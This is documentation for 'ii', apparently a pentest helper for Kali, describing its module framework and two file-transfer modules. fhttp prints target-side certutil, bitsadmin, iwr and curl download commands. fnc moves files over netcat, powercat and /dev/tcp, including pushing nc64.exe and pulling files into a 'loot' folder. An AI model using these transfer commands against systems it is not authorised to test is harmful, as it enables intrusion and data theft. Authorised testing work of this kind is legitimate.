# Loadable modules

A module is a loadable Zsh feature package stored under `II_MODULE_DIR`,
defaulting to `${II_ROOT}/module`. Modules are public commands owned by the Zsh
runtime; this route never starts the Go combo helper. Bundled modules follow the
`fast-<transport>-cmdgen` naming: [fhttp](#fhttp) and
[fnc](#fnc).

## Public interface

| Command | Behavior |
| --- | --- |
| `ii m` | Module help (same as `ii m -h`) |
| `ii m -h`, `ii m --help` | Module help via the normal help route |
| `ii ml [PATTERN]` | List modules; `PATTERN` filters names case-insensitively |
| `ii m ls [PATTERN]` | Same listing as `ii ml` |
| `ii m NAME [ARGS...]` | Invoke module `NAME`, passing all remaining arguments through |

`ii m ls` prints two lines per module: the name (blue when colors are enabled)
and its description text. A missing description prints an empty second line.
The name `ls` is reserved for listing. `-h`/`--help` anywhere in the argument
list is owned by ii help routing, not the module.

Status codes: unknown module name, invalid identity, or a missing entry
function return 2 with a stderr diagnostic; a missing module directory returns
1; runtime failures inside a module use the status the module returns.

## Module file contract

| Element | Rule |
| --- | --- |
| Location | `II_MODULE_DIR/NAME.zsh`, one file per module, no subdirectories in v1 |
| Name | `[a-z0-9]+(-[a-z0-9]+)*`; the basename without `.zsh` |
| Identity | First line is exactly `# ii-module: NAME` |
| Description | Optional first `# description:` line inside the leading comment block |
| Entry | Defines function `ii_module_NAME_run()` (dashes become underscores) |

Discovery lists regular, non-hidden `*.zsh` files sorted by name; symlinks and
other file types are ignored. A module loads lazily on first invocation: the
file is sourced once per shell, then the entry function runs in the calling
shell, so variable, cwd, and function changes persist (same ownership model as
ordinary payload execution). External binaries a module needs are checked at
invocation time, not at plugin load.

Persistent module state belongs in files under `$HOME/.config/ii/module/NAME/`,
not in tmux session variables: session `ii_*` values are the shared operational
store and are session-scoped, while module configuration is machine-local.

## Shared pickers (core)

The core runtime ships the fzf-based helpers that modules build on, in
[ordinary_pick.zsh](../src/zsh/lib/ordinary_pick.zsh); all are sourced into every ii shell.

`ii_zsh_pick_local_file <namespace> [label:pattern ...]` returns a picked local
file path in `REPLY` (status 1 on cancel or when fzf is missing). It has two entry
kinds: saved bins from `$HOME/.config/ii/module/<namespace>/bins.tsv` (label and
path, editable with `a` add / `e` edit path / `d` delete) and the keyword entries
passed by the caller; Enter on a keyword runs `locate` over its pattern and opens
a second fzf over the results (`locate` is a hard dependency for that path only).
`fnc` uses it as its lfile fallback. Non-tty shells drive its prompts through the
`II_PICK_PROMPTS` test hook (newline-separated answers).

`ii_pick_dir_file [start_dir]` is an nnn-like directory browser with no new
dependencies: it lists `start_dir` (default `$PWD`) with directories first
(trailing `/`), then files, plus a `../` entry once you have descended. Enter on
a directory descends into it; Enter on a file selects it (`REPLY` = absolute
path); Esc/quit aborts with status 1, as does an empty directory or missing fzf.
fhttp's lfile prompt opens this browser when the typed answer is empty.

A second shared helper, `ii_pick_method <module> <keyword> <label<TAB>command ...>`
in the same file, selects one of N labeled commands. With an empty keyword the
candidates are all entries; with a keyword they are the entries whose label
contains it (case-insensitive). One candidate is returned directly in `REPLY`
(no TUI); several open an fzf picker over exactly those candidates; zero
(keyword case) returns 2 with a stderr diagnostic. Cancel or missing fzf
returns 1. The selected label is also set in `II_PICK_METHOD_LABEL`. Both
bundled modules use it behind their `--pic`/`-pc` flag (see below).

Four more shared helpers back the module payload sets and the pick-path flow.
`ii_pick_set_load <set_root> <scan_rel> [strip_rel]` lists regular files under
`<set_root>/<scan_rel>` (sorted) and fills `II_PICK_SET_ENTRIES` with
`LABEL<TAB>TEMPLATE`, where TEMPLATE is the file's first line and LABEL is the
file path relative to `<set_root>` with `strip_rel` removed. `ii_pick_render
<template>` replaces every `${name}` token from the `II_PICK_VARS` associative
array (unknown tokens stay verbatim) and returns the result in `REPLY`.
`ii_pick_filter_entries <keyword> <entry...>` sets `II_PICK_FILTERED` to the
entries whose label contains the keyword (case-insensitive substring); an empty
keyword keeps all entries. `ii_pick_report_vars` prints one line,
`rendered k=v ...`, with every `II_PICK_VARS` token in sorted key order, so the
operator sees exactly which variables were resolved after a copy.

`ii_pick_command_select <module> <entry...>` is the full fzf mode machine over
rendered commands (modeled on the payload picker minus execute): `/` filters,
Enter prints the selected command, `y` copies it to the clipboard, `i` edits it
in `$II_PICK_EDITOR`/`$EDITOR` then copies the result, `q` aborts; `l`/`h`
expand and collapse the preview window. It sets `II_PICK_CMD_ACTION`
(enter|y|i), `REPLY` to the final command text and `II_PICK_METHOD_LABEL` to the
selected label; cancel or missing fzf returns 1. An editor given as a path is
checked for executability, a bare name through the commands hash.

`ii_pick_path_flow <module> <entry...>` drives the interactive pick-path prompt
used when `--pic` is absent (see [Pick-path flow](#pick-path-flow)). Non-tty
shells without `II_PICK_PROMPTS` skip the prompt and set print mode with all
entries. It sets `II_PICK_PATH_MODE` (print|copy): print mode fills
`II_PICK_PRINT_ENTRIES`, copy mode sets `REPLY` to the command and
`II_PICK_METHOD_LABEL` to its label. Cancel returns 1, a zero keyword match
returns 2.

All prompt reads go through `ii_pick_read_line <prompt>`, which non-tty shells
drive with the `II_PICK_PROMPTS` test hook (newline-separated answers consumed
one per read).

## fhttp

Fast HTTP file delivery in both directions. `upload` serves a Kali file and
prints the target-side download command; `download` runs `uploadserver` on Kali
and prints the target-side upload command so the target pushes a file back.

```text
ii m fhttp upload   [--os win|lin] [--shell KW] [--lfile PATH] [--rdir DIR] [--lport N] [--pic|-pc [KEYWORD]]
ii m fhttp download [--os win|lin] [--shell KW] [--rfile PATH] [--ldir DIR] [--lport N] [--pic|-pc [KEYWORD]]
```

`--os` selects the target OS segment of the payload set and is required: an
interactive shell prompts `target os (win/lin): ` when it is missing, a
non-interactive shell fails with status 2. `w`/`l` are accepted aliases; any
other value fails with status 2.

`--shell KW` is an optional fuzz keyword matched case-insensitively against the
full path label (`os/shell/method`). Empty (the default) keeps every method of
the chosen OS; a keyword narrows to the labels that contain it as a substring,
so path segments work too: `iwr` matches both `win/powershell/iwr` and
`win/cmd/powershell-iwr`, while `cmd/certutil` pins one entry. A keyword with no
match fails with status 2.

The shell segment of each label chooses the printed command block, the default
`rdir`, and the path-joining style:

| Shell segment | Printed commands (payload-set labels) | Default rdir | RFILE join |
| --- | --- | --- | --- |
| `cmd` | `win/cmd/certutil`, `win/cmd/bitsadmin`, `win/cmd/powershell-iwr`, `win/cmd/wget`, `win/cmd/curl` | `%TEMP%` | backslash |
| `powershell` | `win/powershell/iwr`, `win/powershell/curl` | `$env:temp` | backslash, PS-expanding double quotes |
| `bash` | `lin/bash/wget`, `lin/bash/curl` | `/tmp` | forward slash |

### Payload set

The transfer methods are not hardcoded in the module; they live in a payload
set directory next to the module file:
`<module dir>/fhttp/payloads/<dir>/<os>/<shell>/<method>` (override
the root with `II_FHC_SET_DIR`). Each file is one command template whose first
line uses `${url}` and `${file}` tokens, rendered per invocation. The label
shown in the picker and used for keyword matching is the path relative to the
direction segment — e.g. `win/cmd/powershell-iwr` means "run iwr through
`powershell.exe -NoProfile -Command` from a cmd shell". Adding or editing a
method is a file edit; no module code change is needed.

Variable resolution for `lfile`, `rdir`, and `lport` is explicit flag first,
then the lowercase shell variable, then the live tmux `ii_` value. `lhost`
resolves the same way and is required; a missing `lhost` fails before any port
work. When no explicit `rdir` is given, each candidate renders with its own
shell-segment default; an interactive shell confirms the distinct defaults once
before selection — it prints `target rdir defaults: cmd=%TEMP%\nc64.exe
powershell=$env:temp\nc64.exe` (one entry per segment present in the candidates)
and prompts `confirm [Enter] or type new value> `; Enter accepts, typing a value
replaces the default for every candidate. Non-interactive shells use the
per-candidate defaults without prompting.

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, ports 81 through 91 are probed in order with a real
bind test; the first free port wins. If all eleven fail, upload reports each
port's reason (in use / permission denied) and returns 1. Binding below 1024
requires root or `net.ipv4.ip_unprivileged_port_start` at or below the port. The
probe runs before the lfile prompt: a bare invocation decides the port first.

With no explicit `lfile`, fhttp asks `lfile path [Enter=dir picker]> `. A typed
answer is used as-is; an empty one opens the nnn-like directory browser on `$PWD`
([ii_pick_dir_file](#shared-pickers-core) — Enter descends/selects, Esc aborts).
A non-interactive shell that cannot be asked fails with status 2 and a
use-`--lfile` hint. The old saved-bins/locate picker still exists in the core but
is only wired into fnc now.

The server is `python3 -m http.server PORT --bind 0.0.0.0 --directory DIR` in
the foreground, where DIR is the directory containing `lfile`; it serves that
whole directory (with listing) until Ctrl-C. The filename in the URL is
percent-encoded for space, `#`, `?`, and `&`.

### Pick-path flow

Without `--pic`, both upload and download hand their filtered candidates to the
shared pick-path flow (`ii_pick_path_flow`). A non-interactive shell (no tty, no
`II_PICK_PROMPTS`) skips the prompt and prints every candidate under a
`[ Windows ]` / `[ Linux ]` header. An interactive shell prompts:

```text
pick a path? [Enter=all / KW=fuzz / y=pick]: 
```

| Input | Effect |
| --- | --- |
| Enter | Print all candidates |
| `KW` | Fuzz-filter the labels; exactly one match copies it to the clipboard, several print the matches, none fails with status 2 |
| `y` | Open the fzf command-select over all candidates (Enter prints, y copies, i edits then copies) |
| `KW y` | Same picker over the KW-matched subset only |

A copy prints two lines after it: `rendered k=v ...` with every resolved
template variable in sorted key order (e.g. `rendered file=%TEMP%\nc64.exe
url=http://192.0.2.10:81/nc64.exe`), then `copied <label> to clipboard`. If the
clipboard copy fails, a stderr note is printed and the command follows on stdout
so nothing is lost. The local server starts after either path.

### Download

`ii m fhttp download` is the reverse direction: Kali runs
`uploadserver` and the target pushes a file back. `--rfile` is the target file
path (flag first, then the lowercase shell variable, then the live tmux `ii_`
value) and is required; a bare filename is joined with the shell-default dir
(`%TEMP%`, `$env:temp`, or `/tmp`) and confirmed when interactive. The printed
command is `curl.exe -F "files=@<rfile>" <url>/upload` for `cmd`/`powershell`
and `curl -F ...` for `bash`.

The server is `uploadserver PORT --bind 0.0.0.0 --directory <ldir>` in the
foreground, where `<ldir>` defaults to `$PWD/ii-loot` (created if missing) and
is overridable with `--ldir`; it runs until Ctrl-C. Name collisions use
uploadserver's native auto-rename (`name (1).ext`, `name (2).ext`); no custom
renaming is applied. The module resolves the binary through `command -v` with a
`$HOME/.local/bin` fallback because that location is not on non-interactive
PATHs. Port policy and `lhost` resolution match upload.

On the Kali command line, quote Windows `rfile` values that contain backslashes
(e.g. `--rfile '%TEMP%\x.exe'`) so the shell does not consume them; an unquoted
backslash path can lose its separator and be misread as a bare filename.

### --pic / -pc

`--pic [KEYWORD]` (alias `-pc`) selects one transfer method from the payload
set above and copies just that target command to the clipboard (via
`ii_zsh_clip_copy`) instead of printing the whole block; the local server still
starts afterward. With no keyword and a single-method shell (e.g. download) it
copies directly; with several methods it opens the fzf picker over them. A
keyword narrows to the labels that contain it as a substring, so path segments
work too: `iwr` matches both `win/powershell/iwr` and `win/cmd/powershell-iwr`
(picker), while `powershell-iwr` or `cmd/certutil` pin one entry (direct copy).
One match copies directly, several open the picker over that subset, none
errors with status 2. The copied text is only the target-side command — the
thing to run on the target — never the Kali server line. Like a pick-path copy,
it prints the `rendered k=v ...` variable report and the `copied <label> to
clipboard` confirmation (or the command itself when the clipboard fails).

Sources: [fhttp module](../src/module/fhttp.zsh),
[contract](../test/contract/fhttp).

## fnc

Netcat file delivery in both directions, for targets where HTTP is filtered or
noisy. `upload` runs a local `nc` listener that streams a Kali file to the
target and prints the target-side receive commands; `download` prints the
target-side send commands and receives into `$PWD/ii-loot`. Without `--pic` the
[pick-path flow](#pick-path-flow) applies (non-interactive shells print all
candidates of the chosen mode); with `--pic` one method is chosen and copied.

```text
ii m fnc upload   [--os win|lin] [--shell KW] [--nc-path PATH] [--lfile P] [--rdir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
ii m fnc download [--os win|lin] [--shell KW] [--nc-path PATH] [--rfile P] [--ldir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
```

`--os` and `--shell KW` work as in fhttp: the OS segment is required
(prompted when interactive) and the shell keyword fuzzes the full path label, so
a bare `nc` matches `win/cmd/nc`, `win/cmd/powershell-nc`, and `win/powershell/nc`
across both shells.

`--nc-path` is the nc location **on the target** (flag first, then the lowercase
shell variable `nc_path`, then the live tmux `ii_` value). It is optional: when
unset it defaults to `nc.exe` for `win` and `nc` for `lin`. Only the `nc` and
`powershell-nc` methods reference it (as `${ncbin}`); `powercat`, `dev-tcp`, and
`busybox` use their own binary. The Kali-side backend always uses `nc` from PATH.

Like fhttp, the methods come from a payload set next to the module
file: `<module dir>/fnc/payloads/<dir>/<mode>/<os>/<shell>/<method>`
(override with `II_FNC_SET_DIR`). Templates use `${ncbin}`, `${lhost}`,
`${port}`, and `${file}` tokens. In the default Kali-listens mode (`kl`) the
target connects:

| Shell | Methods (label) | Target command (upload / download) |
| --- | --- | --- |
| `cmd` | `win/cmd/nc`, `win/cmd/powershell-nc` | `<nc> LHOST PORT > rdir\file` / `<nc> -q 0 LHOST PORT < rfile`; `powershell-nc` wraps the same in `powershell.exe -NoProfile -Command "..."` |
| `powershell` | `win/powershell/nc`, `win/powershell/powercat` | `cmd /c "<nc> ..."` (PS 5.1 `>` is UTF-16LE and `<` unsupported) / `powercat.exe -c LHOST -p PORT -o\|-i rfile` |
| `bash` | `lin/bash/nc`, `lin/bash/dev-tcp`, `lin/bash/busybox` | `<nc> ... > rdir/file`; `dev-tcp` = `cat > rfile < /dev/tcp/LHOST/PORT`; `busybox` = `busybox nc ...` |

In target-listens mode (`tl`) the listen command is shell-agnostic, so its
entries live under the `any` shell segment: `<os>/any/nc` and `<os>/any/busybox`.

The download target command carries `-q 0` because traditional nc does not
half-close on stdin EOF: without it the sender (and therefore the Kali
listener) hangs after the transfer. The upload target needs no flag; it exits
when the Kali listener closes.

Variable resolution, the interactive default-`rdir` confirmation, and the
required `lhost` follow fhttp. With no `lfile`, the shared core
picker opens with saved bins from
`$HOME/.config/ii/module/fnc/bins.tsv` and the same keywords
(`nc64`, `nc32`, `kerberoas`).

Port policy: an explicit `lport` is used as-is and fails if occupied or
unbindable. Without one, a non-contiguous list of common nc/reverse-shell ports
is probed in order with a real bind test: 443, 1234, 4444, 8000, 8888, and
9000-9004; the first free port wins. If all fail, the module reports each
port's reason and returns 1.

The Kali listener is traditional netcat with `-q 0`: `nc -l -p PORT -q 0 < lfile`
(upload) or `nc -l -p PORT -q 0 > outfile` (download), in the foreground.
Verified on Kali nc v1.10: upload auto-exits both sides after the file is fully
sent; download auto-exits both sides once the target's `-q 0` sender quits.
Ctrl-C aborts at any time. Upload prints the local file's byte count (`wc -c`)
before listening; comparing it against the target file size verifies a complete
transfer.

Download lands in `$PWD/ii-loot` (created if missing), overridable with
`--ldir`. Unlike uploadserver, the nc listener writes one file per invocation,
so the module applies the same `(N)` auto-rename scheme itself: an existing
`report.exe` yields `report (1).exe`, then `report (2).exe`, and so on.

### --pic / -pc

Same selection model as fhttp: `--pic [KEYWORD]` (alias `-pc`) picks
one method from the payload set above, copies just that target command to the
clipboard, then starts the Kali backend. Keywords match the path labels, so a
bare `nc` matches both `win/cmd/nc` and `win/cmd/powershell-nc` (picker), while
`powershell-nc`, `dev-tcp`, or `cmd/nc` pin one entry (direct copy). One match
copies directly; several open the fzf picker over the matched subset (or the
full catalog with no keyword); none errors with status 2. The copy prints the
same `rendered k=v ...` variable report and `copied <label> to clipboard`
confirmation as fhttp.

### --connect (TLKC)

By default (`kl`, Kali-listens-target-connects) Kali runs the `nc -l` listener
and the target dials it, so `lhost` is required and the local port is probed.
With `--connect` the direction flips to target-listens-kali-connects (`tl`):

- The **target** command becomes a listen form — `<nc> -l -p PORT > rfile`
  (upload) or `<nc> -l -p PORT < rfile` (download); only `nc` and `busybox` are
  offered, since the connect-only methods cannot listen.
- **Kali** dials the target instead of listening. It requires `rhost` (the
  target IP) rather than `lhost`, and retries the connect in a loop until the
  target listener accepts: a refused connect fails before any data flows, so the
  wait is safe and there is no partial-transfer risk. The port is an explicit
  `--lport` or `443` (no local bind test, since the listener is on the target).

`--pic` and `--connect` combine: the catalog is built for the chosen mode first.

Sources: [fnc module](../src/module/fnc.zsh),
[contract](../test/contract/fnc).

## Configuration

| Setting | Default / effect |
| --- | --- |
| `II_MODULE_DIR` | `${II_ROOT}/module`; set before sourcing to use another root. The root is replaced, not merged with the bundled directory. |
| `II_PICK_STATE_DIR` | `$HOME/.config/ii/module`; state root for the shared picker (per-module `bins.tsv` under `<dir>/<namespace>/`). Test hook. |
| `II_PICK_EDITOR` | Editor used by the command-select `i` action; falls back to `$EDITOR`, then `vi`. A path is checked for executability, a bare name through the commands hash. |
| `II_FHC_SET_DIR` | `<module dir>/fhttp/payloads`; alternate payload-set root for fhttp. |
| `II_FNC_SET_DIR` | `<module dir>/fnc/payloads`; alternate payload-set root for fnc. |

Sources: [module framework](../src/zsh/lib/ordinary_module.zsh),
[shared picker](../src/zsh/lib/ordinary_pick.zsh),
[dispatch](../src/zsh/lib/ordinary_runtime.zsh),
[static help](../help/module.txt),
[contract](../test/contract/module).
